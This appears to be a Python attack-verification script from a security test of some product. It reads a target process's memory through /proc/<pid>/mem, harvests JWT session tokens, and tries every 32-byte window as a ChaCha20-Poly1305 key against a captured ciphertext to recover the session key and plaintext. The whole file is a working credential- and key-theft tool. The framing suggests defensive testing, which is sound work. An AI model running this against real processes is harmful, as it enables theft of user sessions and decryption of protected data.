#!/usr/bin/env python3
"""v1.11.4 全端攻击验证重做 — Linux/Web 进程内存扫描（/proc/<pid>/mem）。

本轮重新编写。两种模式：
  jwt  ：在可写内存里找 JWT（EUzI1Ni header / eyJ 前缀），输出前若干个完整令牌
  key  ：用抓到的密文信封做 32B 窗口试解，寻找 session_key；可给 --uuid 把扫描限定在
         会话 UUID 字符串附近的窗口（Python 堆里 dict key 与 value 通常相邻）

用法：
  memscan_proc.py --pid 123 --mode jwt
  memscan_proc.py --pid 123 --mode key --envelope env.json --uuid <session_id>
"""
import argparse
import base64
import json
import os
import re
import sys
import time

from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305

JWT_RE = re.compile(rb"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}")


def regions(pid):
    out = []
    for line in open(f"/proc/{pid}/maps"):
        parts = line.split()
        if "r" not in parts[1] or "w" not in parts[1]:
            continue
        a, b = [int(x, 16) for x in parts[0].split("-")]
        if b - a > 512 * 1024 * 1024 or b - a <= 0:
            continue
        out.append((a, b, line.strip()))
    return out


def read_region(mem, a, b):
    try:
        mem.seek(a)
        return mem.read(b - a)
    except Exception:
        return b""


def mode_jwt(pid, max_regions_bytes=3 * 1024 ** 3):
    tokens = []
    total = 0
    with open(f"/proc/{pid}/mem", "rb", 0) as mem:
        for a, b, desc in regions(pid):
            data = read_region(mem, a, b)
            if not data:
                continue
            total += len(data)
            for m in JWT_RE.finditer(data):
                tok = m.group(0).decode()
                if tok not in tokens:
                    tokens.append(tok)
                    print(f"HIT jwt region={a:x}-{b:x} token={tok[:60]}...")
            if total > max_regions_bytes:
                break
    print(f"SCANNED_BYTES {total} JWT_COUNT {len(tokens)}")
    return tokens


def mode_key(pid, envelope, uuid_str, window=2 * 1024 * 1024):
    nonce = base64.b64decode(envelope["nonce"])
    ct = base64.b64decode(envelope["ciphertext"])
    found = None
    total = 0
    t0 = time.time()
    with open(f"/proc/{pid}/mem", "rb", 0) as mem:
        regs = regions(pid)
        if uuid_str:
            ub = uuid_str.encode()
            # 先找出包含会话 UUID 的内存区域，再整区扫描（Key 与 UUID 都在同一 pymalloc arena/heap 内）
            for a, b, desc in regs:
                data = read_region(mem, a, b)
                if not data or ub not in data:
                    continue
                for off in range(0, len(data) - 31):
                    key = data[off:off + 32]
                    try:
                        pt = ChaCha20Poly1305(key).decrypt(nonce, ct, None)
                        found = (key, pt, a + off, desc)
                        break
                    except Exception:
                        pass
                total += len(data)
                if found:
                    break
        else:
            for a, b, desc in regs:
                data = read_region(mem, a, b)
                for off in range(0, len(data) - 31, 2):
                    key = data[off:off + 32]
                    try:
                        pt = ChaCha20Poly1305(key).decrypt(nonce, ct, None)
                        found = (key, pt, a + off, desc)
                        break
                    except Exception:
                        pass
                total += len(data)
                if found:
                    break
    print(f"SCANNED_BYTES {total} seconds={time.time()-t0:.1f}")
    if found:
        key, pt, addr, desc = found
        print(f"FOUND_KEY addr={hex(addr)} key_hex={key.hex()} plaintext={pt[:160]!r}")
        return {"found": True, "key_hex": key.hex(), "addr": hex(addr),
                "plaintext": pt.decode("utf-8", "replace"), "region": desc}
    print("NO_KEY_FOUND")
    return {"found": False}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pid", type=int, required=True)
    ap.add_argument("--mode", choices=["jwt", "key"], required=True)
    ap.add_argument("--envelope")
    ap.add_argument("--uuid")
    ap.add_argument("--window", type=int, default=2 * 1024 * 1024)
    ap.add_argument("--out")
    args = ap.parse_args()
    if args.mode == "jwt":
        tokens = mode_jwt(args.pid)
        res = {"mode": "jwt", "pid": args.pid, "tokens": tokens}
    else:
        env = json.load(open(args.envelope))
        print(f"envelope nonce={env['nonce'][:16]}... ciphertext_len={len(base64.b64decode(env['ciphertext']))}")
        res = mode_key(args.pid, env, args.uuid, args.window)
        res["mode"] = "key"
        res["pid"] = args.pid
    if args.out:
        json.dump(res, open(args.out, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    return 0


if __name__ == "__main__":
    sys.exit(main())
